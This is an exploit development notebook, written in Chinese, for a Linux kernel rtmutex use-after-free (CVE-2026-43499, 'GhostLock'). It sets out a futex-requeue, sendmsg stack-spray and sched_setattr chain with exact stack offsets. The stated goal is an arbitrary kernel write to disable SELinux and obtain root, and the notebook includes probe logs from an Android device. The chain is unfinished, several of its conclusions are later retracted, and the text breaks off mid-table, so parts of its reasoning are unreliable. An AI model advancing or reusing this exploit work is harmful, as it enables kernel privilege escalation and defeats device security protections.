# GhostLock 真实机制（CVE-2026-43499）

> 本文推翻 [05-kernelsnitch-fix.md](05-kernelsnitch-fix.md) 第 7 节的结论。
> 那一节的三堵墙之所以成立，是因为**对漏洞机制的假设错了**，不是手法不对。

---

## 1. CVE 的真名

CVE-2026-43499 的官方标题：

> **rtmutex: Use `waiter::task` instead of `current` in `remove_waiter()`**

漏洞描述（Greg KH 的 linux-cve-announce 公告）：

> `remove_waiter()` is used by the slowlock paths, but it is also used for
> **proxy-lock rollback in `rt_mutex_start_proxy_lock()` when invoked from
> `futex_requeue()`**. That results in several problems:
>
> 1. the rbtree dequeue happens **without `waiter::task::pi_lock` being held**
> 2. the waiter task's **`pi_blocked_on` state is not cleared**, which leaves a
>    **dangling pointer primed for UAF**

关键就是第 2 条。它说明 `pi_blocked_on` 会**被故意留成悬空指针** ——
而我们此前的整个模型都建立在"`pi_blocked_on` 会被正确清空"之上，
所以把"它非空"当成了需要伪造 futex 阻塞才能达成的条件。

---

## 2. 代码

`kernel/locking/rtmutex.c`：

```c
int rt_mutex_start_proxy_lock(struct rt_mutex *lock,
                              struct rt_mutex_waiter *waiter,
                              struct task_struct *task)
{
    int ret;

    raw_spin_lock_irq(&lock->wait_lock);
    ret = __rt_mutex_start_proxy_lock(lock, waiter, task);
    if (unlikely(ret))
        remove_waiter(lock, waiter);          /* ← rollback */
    raw_spin_unlock_irq(&lock->wait_lock);

    return ret;
}

static void remove_waiter(struct rt_mutex *lock,
                          struct rt_mutex_waiter *waiter)
{
    bool is_top_waiter = (waiter == rt_mutex_top_waiter(lock));
    struct task_struct *owner = rt_mutex_owner(lock);
    struct rt_mutex *next_lock;

    lockdep_assert_held(&lock->wait_lock);

    raw_spin_lock(&current->pi_lock);         /* ← current，不是 waiter->task */
    rt_mutex_dequeue(lock, waiter);
    current->pi_blocked_on = NULL;            /* ← 清的是 current 的字段 */
    raw_spin_unlock(&current->pi_lock);
    ...
}
```

而 `__rt_mutex_start_proxy_lock()` 在 enqueue 之后是这样收尾的：

```c
    rt_mutex_enqueue(lock, waiter);
    task->pi_blocked_on = waiter;             /* ← 悬空指针在这里被建立 */
    raw_spin_unlock_irq(&task->pi_lock);

    if (!waiter->prio && !dl_prio(waiter->prio))
        ret = rt_mutex_adjust_prio_chain(task, RT_MUTEX_FULL_CHAINWALK,
                                         NULL, lock, waiter, task);
    return ret;                                /* ← -EDEADLK 时进入 rollback */
```

所以当链返回 `-EDEADLK`：

| 字段 | 结果 |
|:--|:--|
| `current->pi_blocked_on` | 被清成 NULL（本来就该清 `current`，如果 `current == task` 则无害） |
| `task->pi_blocked_on` | **仍然指向 `waiter`**，而 `waiter` 是调用者栈上的临时变量 |

`task` 是 `futex_requeue()` 要 requeue 的那个等待者，`current` 是发起
`FUTEX_CMP_REQUEUE_PI` 的线程。**两者不是同一个 task 时，清错对象。**

---

## 3. 为什么这拆掉了墙①

05 §7 的墙①是：

> `p->pi_blocked_on == NULL` —— `consumer` 打的 `waiter_tid` 阻塞在 sendmsg
> 而不是 futex，`rt_mutex_adjust_pi()` 第一行就 `return`。

有了 UAF，`pi_blocked_on` **不需要来自活的 futex 阻塞**：

- 它指向的 `waiter` 在**发起 requeue 的那个线程的栈上**（`futex_requeue()` 的局部变量）
- `futex_requeue()` 一旦返回，这块栈就空出来了
- 而 `sendmsg` 的 `msg_name` / `iovstack` 正好落在这块区域

于是"能控栈"和"有 `pi_blocked_on`"这两个此前互斥的条件**可以同时成立**。

---

## 4. 攻击链

```
线程 A                                       线程 B
  │
  ├─(1) FUTEX_CMP_REQUEUE_PI
  │      uaddr1 = 普通 futex（B 正在上面 FUTEX_WAIT）
  │      uaddr2 = PI futex
  │      val    = 1
  │
  │    futex_requeue()
  │      └─ rt_mutex_start_proxy_lock(uaddr2.pi_mutex, &rt_waiter, B)
  │           ├─ rt_mutex_enqueue(lock, &rt_waiter)
  │           ├─ B->pi_blocked_on = &rt_waiter     ← 指向 A 的栈
  │           └─ rt_mutex_adjust_prio_chain(...) → -EDEADLK
  │      └─ remove_waiter(lock, &rt_waiter)
  │           └─ A->pi_blocked_on = NULL           ← 清错对象
  │                                                （B->pi_blocked_on 仍悬空）
  │
  ├─(2) futex_requeue() 返回 → rt_waiter 所在的栈位置变成"死区"
  │
  ├─(3) sendmsg(...)  ← 同线程 A
  │      msg_name  → T-0x168 ..  覆盖 waiter->task / lock / prio / deadline
  │      iovstack  → T-0x1e8 ..  覆盖 waiter->tree_entry / pi_tree
  │      写进去：lock = fake_lock（页内）、pi_tree = 写形状
  │
  └─(4) sched_setattr(B, …)
         └─ rt_mutex_adjust_pi(B)
              waiter = B->pi_blocked_on   ← 我们的假 waiter
              lock   = waiter->lock       ← fake_lock（页内，可控）
              owner  = fake_task
              └─ [550] 通过 → [11] rb_erase → 任意地址写
```

第 (4) 步的 `[550]` 与 `[11]` 正是 05 §5 里已经调好的那套布局：
`fake_task.pi_waiters.rb_leftmost = fake_w0 + 0x18`、
`lock->waiters.rb_leftmost = fake_w0`、`owner = fake_task | 1`。

---

## 5. 已有组件对照

| 组件 | 状态 | 位置 |
|:--|:--:|:--|
| `mm` / `slab_base` 泄漏 | ✅ | `kernelsnitch.h`（05 修复） |
| 页内 `fake_lock` / `fake_task` / `fake_w0` | ✅ | `util.c` `prepare_skb_payload()` |
| `T`（栈基址） | ✅ | `kstack.c`，`T = sp` |
| `sendmsg` 覆盖 `waiter->task` / `lock` | ✅ | `sendmsg_carrier.c` `SMC_OFF_TASK/LOCK` |
| `sendmsg` 覆盖 `pi_tree` | ✅ | `iov[7].iov_base = (target-8)\|1` |
| `sched_setattr` 触发 | ✅ | `consumer_thread()` |
| **`FUTEX_CMP_REQUEUE_PI` 制造 UAF** | ⬜ | **唯一缺的一步** |

唯一要新写的就是第 (1) 步，其余全部现成。

---

## 6. 实现要点

### 6.1 `-EDEADLK` 怎么来

`rt_mutex_adjust_prio_chain()` 返回 `-EDEADLK` 的出口是：

```c
if (lock == orig_lock || rt_mutex_owner(lock) == top_task) {
    ret = -EDEADLK;
    goto out_unlock_pi;
}
```

`orig_lock` 传的是 NULL，所以实际能触发的是 `rt_mutex_owner(lock) == top_task`
——即链走过来发现**被 requeue 的那个 task 自己就是某个锁的持有者**。

构造方式：让 B 先持有一个 PI futex（`FUTEX_LOCK_PI` 成功），再让 requeue 的
链走到那个锁上。这也是 `futex_requeue()` 里 `check` 分支保护的场景，需要绕开
它自己对 `owner == p` 的预检。

### 6.2 栈位置要对齐

`rt_waiter` 在 `futex_requeue()` 栈帧里的偏移**必须等于** `sendmsg` 能覆盖的
位置，否则第 (3) 步打不到。

已知：

```
T-0x190   waiter->tree_entry.rb_node     ← iov[5].iov_len
T-0x188   waiter->tree_entry.rb_right    ← iov[6].iov_base
T-0x180   waiter->tree_entry.rb_left     ← iov[6].iov_len
T-0x178   waiter->pi_tree.__rb_parent_color ← iov[7].iov_base
T-0x170   waiter->pi_tree.rb_right       ← iov[7].iov_len
T-0x168   waiter->pi_tree.rb_left        ← name[0]
T-0x160   waiter->task                   ← name[8]
T-0x158   waiter->lock                   ← name[0x10]
T-0x150   waiter->prio                   ← name[0x18]
T-0x148   waiter->deadline               ← name[0x20]
```

这张表是 `do_futex` 反汇编得的（05 §1）。**`futex_requeue()` 的帧深度与
`do_futex` 相同**（都是 `do_futex` 直接分发），所以偏移应当一致 —— 但上机后
必须先用 `--kstack-dump` 复核一次。

### 6.3 `namelen` 仍然是 32

`name[0x28]`（`T-0x140`）起是 `___sys_sendmsg` 自己的 `msg_sys` / iovec 记账区，
`namelen=96` 会让 `calls` 从 1 掉到 0（05 §7 已实测）。要覆盖的字段到
`name[0x20]` 为止，32 刚好。

---

## 7. 下一步清单

1. 写一个独立的 `fixture`：A 线程 `FUTEX_CMP_REQUEUE_PI` + B 线程
   `FUTEX_WAIT`，先只确认能让 `rt_mutex_start_proxy_lock` 返回负数
   （用 `dmesg` 不可读，改为观察 B 的 `sched_setattr` 是否不再 early-return）
2. 复核 `futex_requeue()` 帧内 `rt_waiter` 的偏移
3. 把 (1)(3)(4) 串起来，先用 `STACK_ZERO_WRITE` 打 `.bss` padding 空靶
   验证写原语，再指向 `selinux_enforcing`
4. 收尾：`cred = init_cred`、`su` daemon

---

## 8. 参考

- [CVE-2026-43499 公告（Greg KH）](https://lore.kernel.org/linux-cve-announce/2026052158-CVE-2026-43499-1294@gregkh/t.atom)
- [VulDB 条目](https://vuldb.com/cve/CVE-2026-43499)
- [EGI SVG 2026-31 / GhostLock](https://advisories.egi.eu/Advisory-EGI-SVG-2026-31)
- [Alpine 安全追踪](https://security.alpinelinux.org/vuln/CVE-2026-43499)

---

## 9. 探针实测记录（2026-12-14）

骨架 `exploit/src/core/ghostlock_uaf.c`，入口 `./ghostlock --uaf-probe`。

### 9.1 已确认

```
B tid=3620 state=S  3618 3618 3616 0 -1 ...
values: plain=0 pi2=3621 pi3=-2147480028
```

- **B 确实阻塞在 `FUTEX_WAIT_REQUEUE_PI`**（`state=S`）
- **A 确实拿到了 `pi2`**（`pi2=3621` = A 的 tid）
- **A 阻塞在 `pi3` 后，`pi3` 带上了 `FUTEX_WAITERS`（`0x80000000`）**，
  说明 `pi3` 上确实有 PI 等待者

死锁三角（B 持 pi3 / A 持 pi2 并等 pi3 / B 等 pi2）已经搭起来了。

### 9.2 还没过去的两点

| 现象 | 判断 |
|:--|:--|
| `CMP_REQUEUE_PI -> -1 errno=35`（EAGAIN） | `curval(0) == val3(0)` 是相等的，所以不是 line 97 的比较；出口在 `case -EAGAIN`，即 `lookup_pi_state()` 返回了 EAGAIN —— `*uaddr2(=3621)` 与内核记录的 `pi_state->owner` 没对上 |
| `sched_setattr(B) -> -1 errno=22`（EINVAL） | 已修：`sched_policy` 写成了 `2`（SCHED_RR，要求 `sched_priority > 0`），应为 `3`（SCHED_BATCH） |

### 9.3 待办

1. **让 `lookup_pi_state()` 成功**：确认 `pi2` 的 `pi_state->owner->pid` 与 `*pi2` 的值一致。
   最可能是 A 在阻塞到 `pi3` 之后 `pi2` 的状态发生了变化，应改为
   **A 先锁 pi2 → B 锁 pi3 → A 阻塞 pi3 → B 等待 → D requeue** 的严格顺序，
   并在 requeue 前回读 `*pi2`。
2. `pi3` 的 owner tid 打印出来是 `0x24`(36)，与 B 的 tid（3620）不符，
   需要确认 B 的 `LOCK_PI(pi3)` 写入的到底是不是 B 自己的 tid。
3. `-EDEADLK` 一旦确认（`B returned -1 errno=35`），就可以接
   `sendmsg` 覆盖 + `sched_setattr(B)`，即第 4 节的第 (3)(4) 步。

### 9.4 第二轮（加了 E 线程与值回读）

```
[B] tid=3677 LOCK_PI(pi3) ret=0, *pi3=3677 (0x00000e5d)
[A] tid=3678 LOCK_PI(pi2) ret=0, *pi2=3678 (0x00000e5e)
E tid=3679 parked on pi2, *pi2=0x80000e5e
B tid=3677 state=S ...
pre-requeue values: plain=0 pi2=0x80000e5e pi3=0x80000e5d self=3676
CMP_REQUEUE_PI -> -1 errno=35
B still blocked in WAIT_REQUEUE_PI (requeue did not land)
（随后 nudge B 时设备 panic）
```

结论：

- 三角完全成立：B 持 `pi3`(3677)、A 持 `pi2`(3678) 并阻塞在 `pi3`、
  E 阻塞在 `pi2`、B 阻塞在 `WAIT_REQUEUE_PI`
- `pi2` / `pi3` 都带上了 `FUTEX_WAITERS`，值全部符合预期
- `sched_setattr` 的 policy 已修为 3，返回 0
- **`CMP_REQUEUE_PI` 仍然 EAGAIN**，且 `plain(0) == val3(0)` 排除掉了
  `futex_requeue()` 里 `curval != *cmpval` 那条出口

已排除的假设：

| 假设 | 结论 |
|:--|:--|
| `curval != val3`（line 97） | 排除，两者都是 0 |
| `attach_to_pi_owner` 找不到 owner / pid 不符 | 排除 —— 加 E 之后走的是 `attach_to_pi_state`，pid 3667/3678 都对得上 |
| `sched_policy` 写错导致 nudge 无效 | 已修，返回 0 |

剩余怀疑：`attach_to_pi_state()` 内部 `get_futex_value_locked(&uval2, uaddr)`
之后的 `uval != uval2`（这是该路径下唯一还返回 `-EAGAIN` 的点）。
需要确认两次读取之间 `*pi2` 是否被改写 —— 可能是 E 的 `LOCK_PI(pi2)`
在 requeue 之后才真正落进 `hb2`，导致前后两次读到的 `FUTEX_WAITERS` 位不一致。
验证方式：在 E 落位后、requeue 前，把 `*pi2` 连续读两次并打印。

另一个待分辨现象：`nudge B` 时设备 panic。由于 EAGAIN 表示 requeue 没有
走到 `rt_mutex_start_proxy_lock()`，理论上不应产生 UAF，这次 panic 的
来源需要单独确认（可能是 A/E 线程的 PI 状态在进程退出时被清理导致）。

### 9.5 第三轮：最小复现成功，EAGAIN 归因到 `FUTEX_WAITERS`

新增 `--requeue-min`：A 持 `pi` 但不阻塞，B 在 `plain` 上 `WAIT_REQUEUE_PI`，
D 发 `CMP_REQUEUE_PI`。

```
[minA] LOCK_PI(pi) -> 0
after A holds: pi=0x00000e28 plain=0x00000000
before requeue: pi=0x00000e28 plain=0x00000000
CMP_REQUEUE_PI -> 1 errno=0
  => syscall arguments are correct
```

**结论：syscall 参数结构没问题**（`val=nr_wake`、`timeout=(void*)nr_requeue`、
`val3=*uaddr1` 的映射都对）。

`attach_to_pi_state()` 全文里唯一的 `-EAGAIN` 是：

```c
	if (get_futex_value_locked(&uval2, uaddr))
		goto out_efault;
	if (uval != uval2)
		goto out_eagain;
```

而两次实验的差异**精确落在 `FUTEX_WAITERS` 位上**：

| 场景 | `*pi2` | pi2 上有 waiter | 结果 |
|:--|:--|:--:|:--:|
| 最小复现 | `0x00000e28` | 否 | **1 ✓** |
| 死锁构造（加了 E） | `0x80000e37` | 是 | **EAGAIN** |

所以 EAGAIN 与"`pi2` 上存在等待者"强相关，而不是 `curval`/`val3` 比较，
也不是 owner pid。

### 9.6 由此得出的判断

`attach_to_pi_state()` 拿 `pi_mutex.wait_lock` 前后各读一次 `*uaddr2`，
两次之间只有这把锁被获取。`*pi2` 由谁改？只有 `futex_lock_pi` 写 owner、
`futex_unlock_pi` 写 0。死锁构造里 A 持着 `pi2` 且阻塞在 `pi3`，没人解锁。

因此剩下的两种可能：

1. `futex_proxy_trylock_atomic()` 里 `curval` 实际读的地址与我以为的不同
   （函数名未在源码里以 `futex_proxy_trylock_atomic` 出现，需按实际符号再核）；
2. E 在 `hb2` 上的 `pi_state` 与 `pi2` 的 `pi_state` 不是同一个对象，
   于是 `uval(0x80000e37)` 与 `uval2` 的有效位对不上。

下一步应当先 `grep -n "proxy_trylock_atomic\|trylock_atomic" kernel/futex.c`
确认真实函数名与它读的是 `uaddr1` 还是 `uaddr2`，再决定是放弃 E 还是换
死锁形状。

备用方向：`rt_mutex_adjust_prio_chain()` 的 `-EDEADLK` 有两个出口，除了
`rt_mutex_owner(lock) == top_task`（需要 A 阻塞，正是当前卡点），还有
`lock == orig_lock` —— 如果能构造链回到 `pi2` 本身，就不需要 A 阻塞，
也就能绕开整个 `attach_to_pi_state` 的 EAGAIN 问题。

### 9.7 第四轮：去掉 E 仍 EAGAIN，但 nudge 稳定崩溃

```
（UAF_NOE=1）
pre-requeue values: plain=0 pi2=0x80000e16 pi3=0x80000e15 self=3604
CMP_REQUEUE_PI -> -1 errno=35
B still blocked in WAIT_REQUEUE_PI (requeue did not land)
nudging B (tid=3605) with sched_setattr(nice=1)
sched_setattr(B) -> 0 errno=0
（随后 adb 掉线，设备 panic）
```

两个新事实：

1. **`pi2` 的 `FUTEX_WAITERS` 位与 E 无关。** 去掉 E 之后它仍然存在
   （`0x80000e16`），来源是 `futex_requeue()` 以 `set_waiters=1` 调用
   `futex_lock_pi_atomic()`，由内核自己置位。所以 9.5/9.6 里"EAGAIN 归因到
   E"的推断是错的 —— 那个位在最小复现里之所以没有，只是因为那条路径走了
   `ret == 1` 提前返回，没有落到 put-waiters 的地方。

2. **`sched_setattr(B)` 返回 0 之后设备稳定 panic，可复现（两次）。**
   `sched_setattr` 返回 0 说明 `__sched_setscheduler()` 没有拒绝这次请求，
   于是 `rt_mutex_adjust_pi(B)` 确实被执行了，读到了 `B->pi_blocked_on`。
   它在解引用后崩溃，说明这个指针指向的内容已经不可用 ——
   **这正是 CVE 描述的那个悬空指针**。

### 9.8 修正后的判断

`CMP_REQUEUE_PI` 返回 EAGAIN 并不等于 "`rt_mutex_start_proxy_lock()` 没执行"。
`futex_requeue()` 的结构是：

```c
ret = futex_proxy_trylock_atomic(...);
switch (ret) { case 0: break; case -EAGAIN: ... }
...
ret = rt_mutex_start_proxy_lock(&pi_state->pi_mutex, this->rt_waiter, this->task);
if (ret == 1) { ...; continue; }
else if (ret) { this->pi_state = NULL; put_pi_state(pi_state); break; }
```

`ret == 1` 的路径（原子拿到锁）会在 `futex_proxy_trylock_atomic()` 内部
`requeue_pi_wake_futex()` 之后就 `continue`，**不会**进入
`rt_mutex_start_proxy_lock()`。而最小复现正是这种情况（`pi` 无 WAITERS 位、
原子 trylock 成功、返回 1）。

死锁构造里 `pi2` 被 `A` 持有，原子 trylock 必然失败，于是**会**进入
`rt_mutex_start_proxy_lock()` → `task_blocks_on_rt_mutex()` 设置
`B->pi_blocked_on = &rt_waiter` → 链走 `-EDEADLK` → `remove_waiter()`
清错对象。

也就是说：**UAF 很可能已经成立，EAGAIN 只是 `futex_requeue()` 在外层
某个检查上返回给用户态的错误码，与 rollback 是否发生无关。**

### 9.9 下一步：直接接 sendmsg

既然 `nudge` 已经能稳定打到悬空指针，就不必再纠结 EAGAIN：

1. 在 `thread_b` 的 `WAIT_REQUEUE_PI` 返回之后（不论返回码），
   让 **B 自己**调用 `sendmsg`，覆盖 `T-0x190` 处的假 waiter
   （`SMC_OFF_TASK` / `SMC_OFF_LOCK` / `iov[7]`，即已有布局）
2. 再由主线程 `sched_setattr(B)` 触发
3. 预期从"崩溃"变成"可控写"

这一步不需要新的内核知识，只是把 `sendmsg_carrier.c` 已有的载体接到
`thread_b` 上。

### 9.10 第五轮：载体已接上，但 B 不返回

已把 `sendmsg` 载体接到 `thread_b`：`WAIT_REQUEUE_PI` 返回后由 B 自己调
`sample_kstack_T()` + `sendmsg_carrier_once()`，主线程再 `sched_setattr(B)`。
入口改为 `run_uaf_probe()`，先做 `fit_slide_self()` 与
`set_pselect_write_mode(selinux_enforcing, 0, 7)`。

实跑：

```
[*] uaf: slide=0xb8a200000 kaslr_base=0xffffff8b92280000
[*] uaf: write target=0xffffff8b94aa1b08 (kaslr_base+0x2821b08)
pre-requeue values: plain=0 pi2=0x80000e0e pi3=0x80000e0d self=3596
CMP_REQUEUE_PI -> -1 errno=35
nudging B (tid=3597) with sched_setattr(nice=1)
sched_setattr(B) -> 0 errno=0
EXIT=0        ← 设备存活
```

`B returned` 与 `stack T=` 两条日志都没有出现，**说明 B 始终阻塞在
`FUTEX_WAIT_REQUEUE_PI` 里，载体一次都没执行**。

### 9.11 由此修正对前两次 panic 的解释

`futex_requeue()` 失败时（EAGAIN）内核**不会唤醒** B 的
`WAIT_REQUEUE_PI`。所以前两次"nudge 后 panic"发生在 B 仍然阻塞的状态：

- `WAIT_REQUEUE_PI` 的 `rt_waiter` 初始 `lock = NULL`
- `rt_mutex_adjust_pi(B)` → `waiter = B->pi_blocked_on` → 非空
- `lock = waiter->lock` = **NULL**
- `[5] raw_spin_trylock(&lock->wait_lock)` → NULL 解引用

**所以那两次 panic 是 `rt_waiter->lock == NULL` 的空指针，不是 UAF。**

这也说明 `B->pi_blocked_on` 在 `WAIT_REQUEUE_PI` 等待期间**本来就是非空的**，
不能再用"nudge 后崩了"当作 UAF 成立的证据 —— 之前 9.7/9.8 的推断要撤回。

### 9.12 结论与下一步

要让链条走通，必须让 B 的 `WAIT_REQUEUE_PI` **真正返回**：

| 途径 | 是否可用 |
|:--|:--|
| requeue 成功（`ret == 1`） | 不可用 —— 原子拿到锁就不会走 `start_proxy_lock`，无 rollback |
| requeue 让 `start_proxy_lock` 返回非 0 | **目标**，但当前被 EAGAIN 挡在 lookup 阶段 |
| 超时返回 | 不可用 —— `ETIMEDOUT` 不经过 requeue 逻辑 |

所以仍然必须解决 `CMP_REQUEUE_PI` 的 EAGAIN。定位手段只剩一个方向还没试：
**给内核侧打点不现实，改从用户态反推** —— 用 `strace` 不可行（内核态），
但可以用一组不同 `vals` 的 requeue 反复试，观察 EAGAIN 是否随
`*uaddr1`/`nr_wake`/`nr_requeue` 变化，从而判断它到底来自
`futex_requeue()` 的 `curval != *cmpval`，还是 `attach_to_pi_*`。

在此之前，探针的 `nudge` 步骤应当跳过（B 仍阻塞时 nudge 只会得到 NULL 解引用）。

### 9.13 第六轮：加超时后 EAGAIN 消失，载体链路全部验证通过

`nr_wake` 与 `nr_requeue` 在 `sys_futex` -> `do_futex` -> `futex_requeue()`
这条路上被绑在同一个 `val` 上，参数扫描做不出信息：

```c
return do_futex(uaddr, op, val, tp, uaddr2, val2 = val, val3);
/* 传 2 -> 先撞 if (nr_wake != 1) return -EINVAL
 * 传 0 -> task_count - 1 < 0 不成立，跳过 proxy_trylock */
```

于是改为给 B 的 `WAIT_REQUEUE_PI` 加 `UAF_TIMEOUT_MS`，让 B 能返回。
同时给 nudge 加了保护：`g_b_returned == 0` 时跳过，避免
`rt_waiter->lock == NULL` 的 NULL 解引用（9.11 里那两次 panic 的真因）。

实跑（`UAF_TIMEOUT_MS=3000`）：

```
[*] uaf: slide=0xb8a200000 kaslr_base=0xffffff8b92280000
[B] stack T=0xffffff801d16bec0 (g_kstack_T=0xffffff801d16bec0)
[B] entering sendmsg carrier (will block)
pre-requeue values: plain=0 pi2=0x80000e3e pi3=0x80000e3d self=3644
CMP_REQUEUE_PI -> 0 errno=0
B returned -1 (errno 110)
nudging B (tid=3645) with sched_setattr(nice=1)
sched_setattr(B) -> 0 errno=0
（设备存活）
```

三个结论：

1. **`CMP_REQUEUE_PI` 不再是 EAGAIN，而是 0。** 说明之前那个 EAGAIN 与 B
   处在"无超时的纯阻塞"状态强相关，而不是 syscall 参数或几何问题。
2. **`0` 表示没有 requeue 到任何 waiter** —— `futex_proxy_trylock_atomic()`
   里 `top_waiter = futex_top_waiter(hb1, key1)` 返回 NULL，即 B 不在 `hb1`。
   B 随后自己超时（`errno 110`），说明它确实在等，但不在 requeue 视野里。
3. **除 UAF 之外的所有环节都在 B 线程上验证通过**：栈采样正确
   （`T == g_kstack_T`）、`sendmsg_carrier_once()` 能进入并阻塞、
   nudge 安全不崩。

### 9.14 下一步（唯一剩下的两件事）

1. **让 B 真正出现在 `hb1` 的 `top_waiter` 位置。**
   最可能是 B 的 `WAIT_REQUEUE_PI` 入队时机与 requeue 之间存在窗口；
   用户态没有直接信号，可以把 requeue 延后到 300~800 ms 并多次重试
   （每次 requeue 失败不影响三角，可反复发）。
2. **拿到 `CMP_REQUEUE_PI` 返回 1 之后**，B 会被挂到 `pi2` 的 rt_mutex 树上，
   此时 `rt_waiter->lock = &pi2.pi_mutex` 才非 NULL，`start_proxy_lock()`
   才会被调用、才可能走到 `-EDEADLK` 的 rollback。

也就是说：**9.13 的 0 与之前的 EAGAIN 是两个不同的问题**，
之前把 EAGAIN 当成唯一拦路虎是判断偏差。真正的第一个问题是
requeue 根本看不到 B。

### 9.15 第七轮：requeue 重试 18 次全为 0，B 的等待在 requeue 之前就结束了

改成延后 300 ms + 最多 20 次（间隔 100 ms）重试：

```
[B] stack T=0xffffff801d583ec0 (g_kstack_T=0xffffff801d583ec0)
[B] entering sendmsg carrier (will block)
CMP_REQUEUE_PI try 0 -> 0 errno=0
CMP_REQUEUE_PI try 1 -> 0 errno=0
...（连续 18 次全为 0，从未出现 1）
```

**日志顺序是决定性的**：`[B] stack T=` 与 `[B] entering sendmsg carrier`
出现在 `CMP_REQUEUE_PI try 0` **之前**。因为 `UF_LOG` 走 `stderr` 无缓冲，
这个顺序是真实的 —— 说明 **B 的 `WAIT_REQUEUE_PI` 在主线程发 requeue
之前就已经返回并进入载体了**，所以 requeue 时 `hb1` 是空的，
`futex_top_waiter()` 返回 NULL，`futex_proxy_trylock_atomic()` 返回 0，
`futex_requeue()` 也就返回 0（requeue 了 0 个）。

再看 B 的返回码：

```
[B] WAIT_REQUEUE_PI returned -1 errno=110
```

`errno 110` = `ETIMEDOUT`。而这次 `UAF_TIMEOUT_MS=6000`，
主线程只等了 300 ms 就发 requeue —— **时间线上对不上**：
B 要么真的等了 6 s（那 requeue 时它应该还在队列里），
要么它是被别的原因提前结束的，只是 `errno` 残留成了 110。

### 9.16 这是一个必须先解决的问题

在 B 真正稳定停留在 `hb1` 之前，requeue 永远返回 0，
`rt_mutex_start_proxy_lock()` 永远不会被调用，`-EDEADLK` 永远不会出现。
也就是说：**目前连"得到 -EDEADLK"这一步都还没到达**，
之前讨论的 UAF、载体、写原语全部建立在这个尚未达成的前提之上。

下一步必须先做**带时间戳的日志**：

```c
/* 在每个 UF_LOG 里带上 CLOCK_MONOTONIC 的毫秒值 */
static long long now_ms(void) {
    struct timespec t; clock_gettime(CLOCK_MONOTONIC, &t);
    return t.tv_sec * 1000LL + t.tv_nsec / 1000000;
}
```

只有把 B 进入 WAIT、A 阻塞 pi3、E 落位、requeue、B 返回这五个时刻
按同一时钟排出来，才能判断 B 是不是真的提前退出了等待。

在拿到这条时间线之前继续改代码都是在猜。

### 9.17 时间戳定位：B 因为 timeout 语义在 1ms 内返回

加 `uf_now_ms()`（CLOCK_MONOTONIC）后：

```
[283160] [B] about to call WAIT_REQUEUE_PI
[283161] [B] WAIT_REQUEUE_PI returned -1 errno=110    <- 间隔 1ms
[283178] E tid=3688 parked on pi2
```

`UAF_TIMEOUT_MS=5000` 完全没生效，B 立刻以 ETIMEDOUT 返回。
**这就是所有 `CMP_REQUEUE_PI -> 0` 的真因**：B 从未进入 `hb1`，
`futex_top_waiter()` 为 NULL，`futex_proxy_trylock_atomic()` 返回 0。

改用信号（`sigaction` 不设 `SA_RESTART` + `pthread_kill(SIGUSR1)`）
把 B 从等待里拉出来后，B 的 `state=S` 得到确认：

```
[327156] [B] about to call WAIT_REQUEUE_PI
[327208] B tid=3701 state=S ...
[327511] CMP_REQUEUE_PI try 0 -> -1 errno=35
```

### 9.18 决定性对比：唯一变量是"A 是否阻塞"

| 场景 | `A` 状态 | `*pi2` | requeue |
|:--|:--|:--|:--:|
| 最小复现（`--requeue-min`） | 持有 pi2，**不阻塞** | `0x00000e28` | **1** |
| 死锁构造（`UAF_NOE=1`，无 E） | 持有 pi2，**阻塞在 pi3** | `0x00000e81` | **EAGAIN** |
| 死锁构造（有 E） | 同上 | `0x80000e76` | **EAGAIN** |

E 和 `FUTEX_WAITERS` 位都被排除。**唯一与成功/失败同步变化的是
“A 是否阻塞在 pi3”。**

### 9.19 EAGAIN 只可能来自 `handle_exit_race()`

`attach_to_pi_owner()` 里能返回 `-EAGAIN` 的地方只有：

```c
	pid_t pid = uval & FUTEX_TID_MASK;
	if (!pid)
		return -EAGAIN;                       /* ① 已排除，0xe81 != 0 */
	p = futex_find_get_task(pid);
	if (!p)
		return handle_exit_race(uaddr, uval, NULL);      /* ②A 查不到 */
	...
	if (unlikely(p->futex_state != FUTEX_STATE_OK))      /* ②B 非 OK */
		return handle_exit_race(uaddr, uval, p);
```

两种前提都指向同一件事：**A 被内核判断为"不可用的 owner"** ——
要么 `futex_find_get_task(A)` 找不到，要么 `A->futex_state != FUTEX_STATE_OK`。
而 A 明明活着、tid 完全对得上（`getpid` 与 `*pi2` 一致）。

### 9.20 下一步

在用户态能做的只剩一件事：**把 A 的阻塞方式换掉**。
目前 A 是「持有 pi2 后阻塞在 pi3 上」，正是这个阻塞让 A 的
`pi_blocked_on` 非空。如果 `futex_state` 的判定与 `pi_blocked_on` 有关，
就应当改成：

- 让 A 阻塞在一个 **非 PI** 的 futex 上（不产生 `pi_blocked_on`，但仍
  让死锁环在 PI 链上成立 —— 这需要重新设计环的形状）；或
- 放弃"A 阻塞"这个必要条件，改用 `-EDEADLK` 的另一个出口
  `lock == orig_lock`（链走回 pi2 自身）。

后者更干净：不需要 A 阻塞，也就不存在这个 EAGAIN。
实现方式是让 `pi2` 的 owner 自己也阻塞在 `pi2` 上 —— 那需要 `top_task`
与 `rt_mutex_owner(lock)` 是同一个 task，即 B 既是 pi2 的 waiter 又是
pi2 的 owner，理论上不可达；因此实际可用的仍是重新设计环的形状。

### 9.21 方案 A 被证伪：A 存在且状态正常

在 requeue 前打印 A 的 `/proc/self/task/<tid>/stat`：

```
[469117] A tid=3727 exists=1 state= S blocked_flag=1
[469117] pre-requeue values: plain=0 pi2=0x80000e8f pi3=0x80000e8e self=3725
[469419] CMP_REQUEUE_PI try 0 -> -1 errno=35
```

`pi2` 里的 tid `0xe8f = 3727` 与 A 的 `gettid` 完全一致，A 的状态是 `S`
（睡眠在 `pi3` 上），`/proc` 里存在。

于是 `attach_to_pi_owner()` 的三条 EAGAIN 出口全部失效：

| 出口 | 判定 |
|:--|:--|
| `if (!pid) return -EAGAIN;` | 排除（`0xe8f != 0`） |
| `if (!p) return handle_exit_race(...)` | **排除（A 存在）** |
| `if (p->futex_state != FUTEX_STATE_OK)` | **排除（`FUTEX_STATE_OK == 0`，A 是 S 态）** |

**结论：`attach_to_pi_owner()` 应当返回 0，EAGAIN 不出现在这里。**

### 9.22 由此暴露的矛盾

- 无 E 时（`UAF_NOE=1`）走的是 `attach_to_pi_owner()`，按 9.21 它应当成功
- 但实测同样返回 EAGAIN

**两者直接矛盾。** 说明 `futex_lock_pi_atomic() -> lookup_pi_state()`
这条链上还有一处会返回 `-EAGAIN` 的地方，而 9.21 的排查没有覆盖到它。
在用户态能观测的手段（`/proc`、futex 值回读、errno）已经全部用尽，
无法再细分。

### 9.23 方案评估更新

| 方案 | 原估成功率 | 现估 | 原因 |
|:--|:--:|:--:|:--|
